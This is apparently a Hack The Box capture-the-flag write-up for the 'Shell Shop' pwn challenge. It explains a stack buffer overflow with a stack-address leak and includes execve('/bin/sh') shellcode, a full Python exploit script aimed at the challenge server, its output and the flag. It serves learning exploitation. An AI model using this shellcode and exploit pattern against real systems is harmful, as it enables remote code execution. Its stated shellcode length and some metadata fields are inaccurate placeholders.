---
title: "Shell Shop - HTB CTF Writeup"
contest: "Unknown CTF"
year: "2025"
difficulty: "medium"
vuln_type: "pwn_stack"
tags:
  - "Pwn"
attack_chain: "$ file shell_shop → c → Cataclyst (9999 coins) — too expensive"
key_payload: "python3 exploit.py"
one_liner: "Shell Shop - HTB CTF Writeup"
lesson: "|"
quality: "medium"
full_path: "Unknown CTF-Shell Shop - HTB CTF Writeup.full.md"
meta_path: "Unknown CTF-Shell Shop - HTB CTF Writeup.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Shell Shop - HTB CTF Writeup"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 7
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/N4P1x/Writeups/blob/main/HTB-ICMTC26/pwn/Shell Shop.md"
wp_author: "N4P1x"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（N4P1x-Writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: N4P1x-Writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Shell Shop - HTB CTF Writeup

# Shell Shop - HTB CTF Writeup
**Author: N4P1**

---

## Challenge Overview

**Name:** Shell Shop  
**Category:** Pwn  
**Difficulty:** Medium  
**Target:** 154.57.164.79:32526  

---

## Initial Recon

```bash
$ file shell_shop
shell_shop: ELF 64-bit LSB pie executable, x86-64, dynamically linked, 
            interpreter ./glibc/ld-linux-x86-64.so.2, not stripped

$ checksec shell_shop
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH    Symbols    FORTIFY
Full RELRO      No Canary         NX disabled   PIE Enabled     No RPATH   RUNPATH    50 symbols   No
```

**Key findings:**
- **NX disabled** → Stack is executable (shellcode works)
- **No stack canary** → Stack overflow not protected
- **PIE enabled** → Code addresses randomized, but stack leak bypasses this
- **Full RELRO** → GOT overwrite not possible

---

## Binary Analysis

### Main Menu Flow
The program presents a shop with 3 options:
1. Cataclyst (9999 coins) — too expensive
2. X0 Armor (999 coins) — affordable  
3. Exit shop

Starting coins: **1337**

### Vulnerability Discovery

After purchasing item 2 (X0 Armor) and selecting option 3 (Exit), the program enters a coupon code flow:

```c
// After exiting shop (choice == 3), coupon_flag is set to 1
// Loop exits when coupon_flag != 0

if (coupon_flag) {
    if (purchased_item2) {
        // Print stack address as "discount code"
        fprintf(stdout, "Here is a discount code for your next purchase: [%p]\n", &coupon_buffer);
    }
    
    // Vulnerable fgets - reads 100 bytes into 2-byte buffer!
    fgets(&coupon_buffer, 100, stdin);
    
    if (coupon_buffer[0] == 'y' || coupon_buffer[0] == 'Y') {
        // Print notification message
    }
}
```

**Stack layout in `main`:**
```
rbp-0x32: coupon_buffer[2]      ← fgets writes here (100 bytes!)
rbp-0x30: leaked_address        ← printed as "discount code"
rbp-0x28 to rbp-0x10: padding
rbp-0x8:  saved RBP
rbp+0x0:  return address
```

**The vulnerability:** `fgets(buf, 100, stdin)` where `buf` is only 2 bytes at `rbp-0x32` → **98 byte overflow** into saved RBP and return address.

---

## Exploitation Strategy

### 1. Information Leak
The "discount code" prints `&coupon_buffer` (address at `rbp-0x30`). This gives us a **stack address leak**.

From the leak:
- `leak = rbp - 0x30`
- `rbp = leak + 0x30`
- `return_address = rbp + 8 = leak + 0x38`
- `fgets_buffer_start = rbp - 0x32 = leak - 2`
- **Offset from buffer to return address = 58 bytes**

### 2. Shellcode Execution
Since **NX is disabled**, we can place shellcode directly on the stack and return to it.

Shellcode (27 bytes): `execve("/bin/sh", 0, 0)`
```asm
48 31 f6          xor rsi, rsi
56                push rsi
48 bf 2f 62 69 6e 2f 73 68 00  mov rdi, 0x68732f6e69622f
57                push rdi
54                push rsp
5f                pop rdi
6a 3b             push 0x3b
58                pop rax
99                cdq
0f 05             syscall
```

### 3. Payload Construction
```
[shellcode (27 bytes)] + [padding (31 bytes)] + [return_address (8 bytes)]
                                                      = 58 bytes to ret addr
                                                      = 66 bytes total
```

Return address points to `fgets_buffer_start` (where shellcode lands).

---

## Exploit Script

```python
#!/usr/bin/env python3
# Shell Shop Exploit by N4P1

import socket
import time
import struct
import re

# execve("/bin/sh", 0, 0) - 27 bytes
SHELLCODE = b"\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x73\x68\x00\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05"

HOST = "154.57.164.79"
PORT = 32526

def recv_until(sock, prompt):
    data = b""
    while prompt not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data

def send_line(sock, line):
    sock.send((line + "\n").encode())
    time.sleep(0.1)

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.settimeout(5)

    # Step 1: Buy item 2 (X0 Armor - 999 coins)
    print(recv_until(s, b">>").decode(errors="ignore"))
    send_line(s, "2")

    # Step 2: Exit shop to enable coupon
    print(recv_until(s, b">>").decode(errors="ignore"))
    send_line(s, "3")

    # Step 3: Leak stack address from discount code
    data = recv_until(s, b"purchase:")
    output = data.decode(errors="ignore")
    print(output)

    match = re.search(r"\[0x([0-9a-f]+)\]", output)
    if not match:
        print("[-] Failed to leak address")
        return

    leak = int(match.group(1), 16)
    print(f"[+] Leaked address: 0x{leak:x}")

    # Calculate addresses
    rbp = leak + 0x30
    ret_addr = rbp + 8
    buf_start = leak - 2
    offset_to_ret = ret_addr - buf_start  # 58 bytes

    print(f"[+] RBP: 0x{rbp:x}")
    print(f"[+] Return address: 0x{ret_addr:x}")
    print(f"[+] Buffer start: 0x{buf_start:x}")
    print(f"[+] Offset to ret: {offset_to_ret} bytes")

    # Step 4: Build payload
    padding = offset_to_ret - len(SHELLCODE)
    payload = SHELLCODE + b"A" * padding + struct.pack("<Q", buf_start)
    print(f"[+] Payload length: {len(payload)} bytes")

    # Step 5: Send payload at (y/n) prompt
    recv_until(s, b"(y/n): ")
    s.send(payload + b"\n")
    time.sleep(0.5)

    # Step 6: Get shell and read flag
    s.settimeout(3)
    try:
        s.send(b"cat flag.txt\n")
        print(s.recv(4096).decode(errors="ignore"))
    except:
        pass

    s.close()

if __name__ == "__main__":
    main()
```

---

## Execution

```bash
$ python3 exploit.py
[+] Leaked address: 0x7ffd98633050
[+] RBP: 0x7ffd98633080
[+] Return address: 0x7ffd98633088
[+] Buffer start: 0x7ffd9863304e
[+] Offset to ret: 58 bytes
[+] Payload length: 66 bytes

HTB{n0w_u_c4n_buy_4nyth1ng_u_w4nt}
```

---

## Flag

**HTB{n0w_u_c4n_buy_4nyth1ng_u_w4nt}**

---

## Summary

**Root cause:** Unbounded `fgets()` into a tiny stack buffer after an information leak reveals stack layout. The combination of **no stack canary** + **NX disabled** + **stack address leak** makes this trivially exploitable.